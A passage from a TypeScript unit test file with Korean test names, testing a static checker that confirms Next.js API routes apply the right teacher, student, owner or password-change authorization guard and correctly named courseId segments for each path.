    ["requireOwner (courseId 라우트의 가드가 아님)", `export const POST = apiRoute(async () => { await requireOwner(); return new Response(); });`],
    ["requirePasswordChange (courseId 라우트의 가드가 아님)", `export const POST = apiRoute(async () => { await requirePasswordChange(); return new Response(); });`],
    ["여러 핸들러 중 하나만 상수", `export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { await requireTeacher((await params).courseId); return new Response(); });
export const DELETE = apiRoute(async (_r: Request, { params }: Ctx) => { await requireTeacher("x"); return new Response(); });`],
    ["학생 가드도 같은 규칙", `export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { await requireStudent((await params).id); return new Response(); });`],
  ];

  it.each(okCourse)("[courseId] 관리자 라우트 통과: %s", (_name, body) => {
    expect(findViolations("route.ts", withHead(body), COURSE_ROUTE)).toEqual([]);
  });

  it.each(okStudentCourse)("[courseId] 학생 라우트 통과: %s", (_name, body) => {
    expect(findViolations("route.ts", withHead(body), STUDENT_COURSE_ROUTE)).toEqual([]);
  });

  it.each(badCourse)("[courseId] 라우트 위반을 잡는다: %s", (_name, body) => {
    expect(findViolations("route.ts", withHead(body), COURSE_ROUTE).length).toBeGreaterThan(0);
  });

  it("학생 경로에서 requireTeacher는 위반이다 (관리자 경로의 반대)", () => {
    const teacher = withHead(`export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { await requireTeacher((await params).courseId); return new Response(); });`);
    expect(findViolations("route.ts", teacher, STUDENT_COURSE_ROUTE).length).toBeGreaterThan(0);
    expect(findViolations("route.ts", teacher, COURSE_ROUTE)).toEqual([]);
  });

  it("가드 종류 판정은 route group·parallel 폴더를 걷어 내고, admin 화면 폴더 아래 route handler도 관리자 경로다", () => {
    const teacher = withHead(`export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { await requireTeacher((await params).courseId); return new Response(); });`);
    const student = withHead(`export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { await requireStudent((await params).courseId); return new Response(); });`);
    for (const route of [
      "(admin)/api/admin/courses/[courseId]/students", // 오탐 방지: 그룹 폴더가 앞에 있어도 관리자 경로
      "api/(g)/admin/courses/[courseId]/export",
      "api/@slot/admin/courses/[courseId]/export",
      "admin/(panel)/courses/[courseId]/export", // 화면 폴더 아래 다운로드 등
      "admin/courses/[courseId]/export",
    ]) {
      expect(findViolations("route.ts", teacher, route), route).toEqual([]);
      expect(findViolations("route.ts", student, route).length, route).toBeGreaterThan(0);
    }
    for (const route of ["(student)/api/courses/[courseId]/progress", "api/courses/(g)/[courseId]/progress"]) {
      expect(findViolations("route.ts", student, route), route).toEqual([]);
      expect(findViolations("route.ts", teacher, route).length, route).toBeGreaterThan(0);
    }
    // [courseId]는 group 폴더 뒤에 있어도 알아본다 (상수 인자는 위반)
    const constant = withHead(`export const GET = apiRoute(async () => { await requireTeacher("c"); return new Response(); });`);
    expect(findViolations("route.ts", constant, "api/admin/courses/(g)/[courseId]/x").length).toBeGreaterThan(0);
  });

  it("강좌 세그먼트 이름 검사: courses 뒤의 [id]·[cid]·catch-all은 위반, 다른 리소스의 [id]는 통과", () => {
    for (const route of [
      "api/admin/courses/[id]",
      "api/admin/courses/[cid]/students",
      "api/admin/courses/[courseid]",
      "api/admin/courses/[...slug]",
      "api/admin/courses/[[...slug]]",
      "api/courses/[id]/progress",
      "api/admin/[course]/x",
      "api/admin/[myCourseId]/x",
      "api/admin/courses/(g)/[id]", // route group은 URL에 없다
      "api/admin/courses/@slot/[id]", // parallel route도 마찬가지
      "api/admin/(g)/courses/(h)/[cid]/students",
      "api/admin/(.)courses/[id]", // intercepting 폴더는 접두만 떼면 courses다
      "api/admin/(..)courses/[cid]",
      "api/admin/(...)courses/[id]/students",
    ]) {
      expect(courseSegmentViolations(route).length, route).toBeGreaterThan(0);
    }
    for (const route of [
      "api/admin/courses",
      "api/admin/courses/[courseId]",
      "api/admin/courses/[courseId]/students/[id]",
      "api/admin/courses/[courseId]/students/[id]/move",
      "api/admin/school-years/[id]",
      "api/admin/teachers/[id]/disable",
      "api/admin/(g)/courses/(h)/[courseId]/students",
      "api/admin/courses/@slot/[courseId]",
      "api/admin/(.)courses/[courseId]",
    ]) {
      expect(courseSegmentViolations(route), route).toEqual([]);
    }
  });

  it("같은 코드도 [courseId] 밖 경로에서는 courseId 규칙을 적용하지 않는다", () => {
    const constant = withHead(`export const GET = apiRoute(async () => { await requireTeacher("course-1"); return new Response(); });`);
    expect(findViolations("route.ts", constant, "api/admin/teachers/[id]")).toEqual([]);
    expect(findViolations("route.ts", constant, "api/admin/courses")).toEqual([]);
    expect(findViolations("route.ts", constant, COURSE_ROUTE).length).toBeGreaterThan(0);
  });

  // 강좌 밖 경로의 가드 종류 표(변이 시험): 가드 종류만 바꿔 끼워도 정적 검사가 실패해야 한다.
  describe("강좌 밖 경로의 가드 종류 표", () => {
    const handler = (guard: string) => withHead(`export const GET = apiRoute(async () => { await ${guard}(); return new Response(); });`);
    const violations = (route: string, guard: string) => findViolations("route.ts", handler(guard), route);

    it.each([
      ["api/admin/teachers", "requireOwner"],
      ["api/admin/me", "requireTeacher"],
      ["api/admin/files/[fileId]", "requireTeacher"],
      ["api/admin/(g)/school-years/[id]", "requireTeacher"],
      ["admin/(panel)/export", "requireTeacher"],
      ["api/auth/teacher/password", "requirePasswordChange"],
      ["api/me", "requireStudent"],
    ])("통과: %s 의 %s", (route, guard) => {
      expect(violations(route, guard)).toEqual([]);
    });

    it.each([
      // 강좌 밖 admin 라우트에 학생 가드를 쓰면 실패한다
      ["api/admin/me", "requireStudent"],
      ["api/admin/files/[fileId]", "requireStudent"],
      ["api/admin/school-years", "requireStudent"],
      ["api/admin/(g)/teachers", "requireStudent"],
      ["admin/(panel)/export", "requireStudent"],
      ["api/admin/files/[fileId]", "requirePasswordChange"],
      // 교사 로그인 단계 경로는 그 가드뿐
      ["api/auth/teacher/password", "requireTeacher"],
      ["api/auth/teacher/password", "requireOwner"],
      ["api/auth/teacher/password", "requireStudent"],
      // 학생 경로는 강좌 아래만: 강좌 밖 학생 가드는 api/me 말고는 실패한다
      ["api/files/[fileId]", "requireStudent"],
      ["api/problems", "requireStudent"],
      ["api/me/extra", "requireStudent"],
      ["api/me", "requireTeacher"],
      // 어느 줄에도 안 맞는 강좌 밖 경로는 가드 종류와 무관하게 실패한다
      ["api/reports", "requireTeacher"],
    ])("위반을 잡는다: %s 의 %s", (route, guard) => {
      expect(violations(route, guard).length).toBeGreaterThan(0);
    });
  });

  it.each(ok)("통과: %s", (_name, body) => {
    expect(findViolations("route.ts", withHead(body), PLAIN_ROUTE, false)).toEqual([]);
  });

  it.each(bad)("위반을 잡는다: %s", (_name, source) => {
    expect(findViolations("route.ts", source, PLAIN_ROUTE, false).length).toBeGreaterThan(0);
  });

  it("route.js·route.tsx 확장자의 파일도 같은 규칙으로 검사한다", () => {
    const good = withHead(`export const GET = apiRoute(async () => { await requireStudent(); return new Response(); });`);
    const evil = withHead(`export async function GET() { return new Response(); }`);
    for (const name of ["route.js", "route.jsx", "route.tsx"]) {
      expect(findViolations(name, good, PLAIN_ROUTE, false), name).toEqual([]);
      expect(findViolations(name, evil, PLAIN_ROUTE, false).length, name).toBeGreaterThan(0);
    }
  });
});
